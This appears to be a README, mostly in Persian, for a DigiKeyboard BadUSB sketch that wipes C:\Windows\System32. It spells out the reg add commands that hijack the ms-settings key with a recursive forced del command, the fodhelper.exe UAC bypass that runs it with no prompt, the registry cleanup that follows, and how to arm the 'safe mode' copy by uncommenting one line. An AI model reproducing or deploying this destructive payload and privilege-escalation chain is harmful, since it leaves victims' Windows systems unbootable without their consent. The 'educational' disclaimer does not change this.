# DeleteSystem32_NoUAC.ino

> ⛔ **DESTRUCTIVE — EDUCATIONAL USE ONLY. TEST ON A VM.**
> Deletes `C:\Windows\System32` files with **NO UAC prompt** (fodhelper bypass).
> Windows will not boot afterwards.

نسخه‌ی بدون UAC از `DeleteSystem32` — با **fodhelper bypass** فایل‌های System32 را پاک می‌کند.

---

## 🎯 کاری که انجام می‌دهد

1. `reg add` → hijack `ms-settings` → مقدار: `cmd /c del /f /s /q /a C:\Windows\System32\*.*`
2. `reg add` → `DelegateExecute` خالی
3. `fodhelper.exe` → auto-elevate → **del بدون هیچ تأییدی اجرا می‌شود**
4. `reg delete` → پاک‌سازی کلید

---

## 🌍 محدودیت‌ها

| مورد | توضیح |
|------|--------|
| **زبان کیبورد** | فقط English (US) |
| **UAC bypass** | ممکن است روی آخرین بیلدهای Win11 پچ شده باشد |

---

## 🛡️ وضعیت اجرا (SAFE MODE)

این نسخه در حالت **ایمن** است — `fodhelper.exe` اجرا نمی‌شود و payload فعال نمی‌گردد. دو `reg add` اول فقط کلید registry می‌نویسند (مرحله‌ی آخر پاکشان می‌کند).

### برای فعال‌سازی واقعی

کامنت `//` بالای `runDlg("fodhelper.exe")` را بردار و دوباره فلش کن — **بدون هیچ تأیید UAC** پاک‌سازی شروع می‌شود.

---

## 📖 دستور del

`del /f /s /q /a C:\Windows\System32\*.*` — حذف همه‌ی فایل‌ها در System32 و زیرپوشه‌ها، بدون hỏi، شامل hidden/system.

---

## 📚 فایل‌های مرتبط

- `DeleteSystem32/` — نسخه‌ی عادی (UAC دستی + Enter کامنت)
- `DeleteSystem32_AnyLanguage_NoUAC/` — نسخه‌ی همه‌ی زبان‌ها
- `DIGIKEYBOARD_GUIDE.md` — راهنمای کامل DigiKeyboard

---

**فقط برای آموزش — استفاده‌ی غیرمجاز غیرقانونی است**
